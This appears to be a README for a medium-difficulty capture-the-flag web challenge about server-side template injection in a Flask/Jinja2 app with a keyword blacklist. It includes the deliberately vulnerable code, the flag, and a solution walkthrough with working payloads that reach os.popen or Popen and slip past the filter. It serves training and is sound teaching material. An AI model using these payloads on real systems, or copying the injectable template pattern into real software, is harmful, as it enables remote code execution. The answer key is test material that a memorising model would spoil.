# 😠 The Angry Calculator - SSTI Challenge

## 📋 Challenge Information

| Field | Value |
|-------|-------|
| **Difficulty** | MEDIUM |
| **Category** | Web - SSTI (Server-Side Template Injection) |
| **Points** | 250-350 (suggested) |
| **Flag** | `CTF{wh0_kn3w_m4th_c0uld_h4ck}` |

---

## 🚀 Quick Start

```bash
docker build -t angry-calc .
docker run -d -p 41567:41567 angry-calc
```

Access: **http://localhost:41567**

---

## 📖 Challenge Scenario

> *Mr. Peterson's "Angry Calculator" - a math quiz portal built by a disgruntled math teacher.*
>
> *Enter your name to start the quiz... but the server reflects your input in a suspicious way.*
>
> *Some words are "blocked" for security, but can you bypass the filter?*

---

## 🎯 Vulnerability

### SSTI with Blacklist Filter

**Vulnerable Code:**
```python
template = f"<h1>Hello {name}, let's do some math!</h1>"
greeting = render_template_string(template)
```

**Blacklisted words:**
- `os`, `system`, `popen`, `subprocess`
- `eval`, `exec`, `import`, `open`, `read`
- `flag`, `__builtins__`

**Bypasses:**
- Blacklist is case-sensitive! (`OS` not blocked)
- Use `__class__` → `__mro__` → `__subclasses__()` chain
- String concatenation: `'fl'+'ag'`
- `attr()` filter in Jinja2

---

## 🎮 Solution Walkthrough

### Step 1: Confirm SSTI
Input: `{{ 7*7 }}`
Output: `Hello 49, let's do some math!`

### Step 2: Explore Object Chain
Input: `{{ ''.__class__.__mro__ }}`
Shows: `(<class 'str'>, <class 'object'>)`

### Step 3: Find Useful Subclass
Input: `{{ ''.__class__.__mro__[1].__subclasses__() }}`
Look for `subprocess.Popen` or `os._wrap_close`

### Step 4: Bypass Filter & Read Flag

**Option A: Using __getitem__ with string concat**
```
{{ ''.__class__.__mro__[1].__subclasses__()[X]('cat /tmp/fl''ag.txt',shell=True,stdout=-1).communicate() }}
```
(Where X is the index of Popen)

**Option B: Using cycler (Jinja2 built-in)**
```
{{ cycler.__init__.__globals__.os.popen('cat /tmp/fl''ag.txt').read() }}
```

**Option C: Config/Request objects**
```
{{ config.__class__.__init__.__globals__['o''s'].popen('cat /tmp/fla''g.txt').read() }}
```

### Step 5: Get Flag
Output contains: `CTF{wh0_kn3w_m4th_c0uld_h4ck}`

---

## 💡 Why It's Harder

1. **Basic blacklist** - Common keywords blocked
2. **Players must know bypass techniques:**
   - Object chain traversal
   - String concatenation
   - Case manipulation
   - Finding alternative paths

---

## 📚 Learning Objectives

1. **Template injection mechanics** - How Jinja2 evaluates expressions
2. **Python object model** - `__class__`, `__mro__`, `__subclasses__()`
3. **Filter bypass techniques** - String concat, case tricks
4. **Code execution chains** - Finding gadgets in Python stdlib

---

## 🗂️ Files

```
MEDIUM/2/
├── app.py           # Flask with SSTI vuln + blacklist
├── Dockerfile       # Container config
├── requirements.txt
└── README.md
```

**Port:** 41567

---

## 🏷️ Tags

`web` `ssti` `jinja2` `filter-bypass` `medium`
